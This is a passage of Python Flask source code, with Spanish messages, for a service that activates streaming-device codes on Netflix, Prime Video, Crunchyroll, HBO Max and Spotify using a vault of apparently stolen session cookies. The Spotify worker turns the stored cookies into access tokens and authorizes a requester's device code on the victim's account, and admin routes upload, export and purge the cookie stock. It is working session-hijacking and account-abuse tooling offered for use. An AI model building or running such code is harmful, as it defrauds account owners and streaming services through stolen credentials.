    return {"success": False, "error": "No quedaron cookies vivas para HBO Max.", "dead_burned": dead_burned}


def activate_spotify_worker(code: str) -> dict:
    candidates = get_candidate_files(service="sp")
    if not candidates:
        return {"success": False, "error": "Sin cookies disponibles de Spotify.", "dead_burned": 0}
    dead_burned = 0
    for _, fname, fpath in candidates:
        try:
            content = open(fpath, "r", encoding="utf-8", errors="ignore").read()
        except Exception:
            continue
        sp_data = parse_spotify_data(content)
        if not (sp_data.get("sp_dc") or sp_data.get("access_token")):
            if remove_global_cookie(fname):
                dead_burned += 1
            continue
        sess = requests.Session()
        sess.headers.update({"User-Agent": DESKTOP_UA, "Accept": "application/json"})
        for k, v in sp_data.items():
            if k in SPOTIFY_COOKIE_KEYS:
                sess.cookies.set(k, v, domain=".spotify.com")
        try:
            access_token = sp_data.get("access_token")
            if not access_token:
                r_tok = sess.get("https://open.spotify.com/api/token", params={"reason": "init", "productType": "web-player"}, timeout=REQUEST_TIMEOUT)
                if r_tok.status_code != 200:
                    if remove_global_cookie(fname):
                        dead_burned += 1
                    continue
                tj = r_tok.json() if r_tok.text else {}
                access_token = tj.get("accessToken")
                if not access_token or tj.get("isAnonymous"):
                    if remove_global_cookie(fname):
                        dead_burned += 1
                    continue
            r_me = sess.get("https://api.spotify.com/v1/me", headers={"Authorization": f"Bearer {access_token}"}, timeout=REQUEST_TIMEOUT)
            if r_me.status_code != 200:
                if remove_global_cookie(fname):
                    dead_burned += 1
                continue
            mj = r_me.json()
            r_act = sess.post(
                "https://accounts.spotify.com/api/device/authorize",
                headers={"Authorization": f"Bearer {access_token}", "Content-Type": "application/json", "Origin": "https://www.spotify.com"},
                json={"user_code": code.upper()}, timeout=REQUEST_TIMEOUT,
            )
            if r_act.status_code in (200, 204):
                return {
                    "success": True, "service": "Spotify",
                    "email": mj.get("email") or mj.get("display_name") or "Unknown",
                    "country": str(mj.get("country") or "Unknown"),
                    "plan": str(mj.get("product") or "Free").capitalize(),
                    "dead_burned": dead_burned,
                }
            return {"success": False, "error": f"Código inválido o vencido ({r_act.status_code}).", "dead_burned": dead_burned}
        except Exception:
            continue
    return {"success": False, "error": "No quedaron cookies vivas para Spotify.", "dead_burned": dead_burned}


def _validate_code_for_service(svc: str, code: str) -> bool:
    c = code.strip().upper()
    if svc == "nf":
        return bool(re.fullmatch(r"\d{8}", re.sub(r"\D", "", c)))
    if svc == "cr":
        return bool(re.fullmatch(r"[A-Z0-9]{4,12}", c))
    if svc == "hbo":
        return bool(re.fullmatch(r"\d{6}", c))
    if svc == "sp":
        return bool(re.fullmatch(r"[A-Z0-9-]{4,16}", c))
    if svc == "pv":
        return len(re.sub(r"[^A-Z0-9]", "", c)) == 6
    return False


# ================= RUTAS WEB Y API =================
@app.route("/")
def index():
    return render_template("index.html")


@app.route("/api/activate", methods=["POST"])
def api_activate():
    data = request.get_json(silent=True) or {}
    svc = str(data.get("service", "")).lower().strip()
    raw_code = str(data.get("code", "")).strip()

    if svc not in SERVICE_META:
        return jsonify({"success": False, "error": "Plataforma no válida."}), 400

    code = re.sub(r"\D", "", raw_code) if svc == "nf" else (re.sub(r"[^A-Z0-9]", "", raw_code.upper()) if svc == "pv" else raw_code.upper())
    if not _validate_code_for_service(svc, code):
        return jsonify({"success": False, "error": f"Código inválido. Ejemplo: {SERVICE_META[svc]['example']}"}), 400

    worker = {
        "nf": activate_netflix_worker,
        "pv": activate_prime_worker,
        "cr": activate_crunchyroll_worker,
        "hbo": activate_hbo_worker,
        "sp": activate_spotify_worker,
    }[svc]

    result = worker(code)
    with stats_lock:
        stats["total_attempts"] += 1
        stats["dead_burned"] += result.get("dead_burned", 0)
        if result.get("success"):
            stats["successful"] += 1
        else:
            stats["failed"] += 1

    return jsonify(result)


@app.route("/api/admin/status")
def admin_status():
    return jsonify({"authenticated": bool(session.get("is_admin"))})


@app.route("/api/admin/login", methods=["POST"])
def admin_login():
    data = request.get_json(silent=True) or {}
    if data.get("password") == ADMIN_PASSWORD:
        session["is_admin"] = True
        return jsonify({"success": True})
    return jsonify({"success": False, "error": "Contraseña incorrecta."}), 401


@app.route("/api/admin/logout", methods=["POST"])
def admin_logout():
    session.pop("is_admin", None)
    return jsonify({"success": True})


@app.route("/api/admin/vault")
def admin_vault():
    if not session.get("is_admin"):
        return jsonify({"error": "No autorizado"}), 401
    counts = {svc: count_global_cookies(svc) for svc in SERVICE_META}
    files = {svc: list_cookie_files(VAULT_DIR, service=svc) for svc in SERVICE_META}
    with stats_lock:
        st = dict(stats)
    return jsonify({"total": count_global_cookies(), "counts": counts, "files": files, "stats": st})


@app.route("/api/admin/upload", methods=["POST"])
def admin_upload():
    if not session.get("is_admin"):
        return jsonify({"error": "No autorizado"}), 401
    svc = request.form.get("service", "").lower().strip()
    if svc not in SERVICE_META:
        return jsonify({"success": False, "error": "Plataforma inválida."}), 400
    f = request.files.get("file")
    if not f or not f.filename:
        return jsonify({"success": False, "error": "Seleccioná un archivo."}), 400
    added, skipped = ingest_bytes_into_global_vault(f.read(), f.filename, svc)
    return jsonify({"success": True, "added": added, "skipped": skipped, "count": count_global_cookies(svc)})


@app.route("/api/admin/delete_file", methods=["POST"])
def admin_delete_file():
    if not session.get("is_admin"):
        return jsonify({"error": "No autorizado"}), 401
    data = request.get_json(silent=True) or {}
    fname = data.get("filename", "")
    ok = remove_global_cookie(fname)
    return jsonify({"success": ok})


@app.route("/api/admin/clear_service", methods=["POST"])
def admin_clear_service():
    if not session.get("is_admin"):
        return jsonify({"error": "No autorizado"}), 401
    data = request.get_json(silent=True) or {}
    svc = str(data.get("service", "")).lower().strip()
    if svc not in SERVICE_META:
        return jsonify({"success": False}), 400
    deleted = clear_platform_cookies(svc)
    return jsonify({"success": True, "deleted": deleted})


@app.route("/api/admin/export/<svc>")
def admin_export(svc):
    if not session.get("is_admin"):
        return jsonify({"error": "No autorizado"}), 401
    if svc not in SERVICE_META:
        return jsonify({"error": "Plataforma inválida"}), 400
    data = build_platform_zip(svc)
    if not data:
        return jsonify({"error": "Sin cookies para exportar"}), 404
    return send_file(io.BytesIO(data), mimetype="application/zip", as_attachment=True, download_name=f"cookies_{svc}.zip")


ensure_dirs()

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=5000, debug=False)
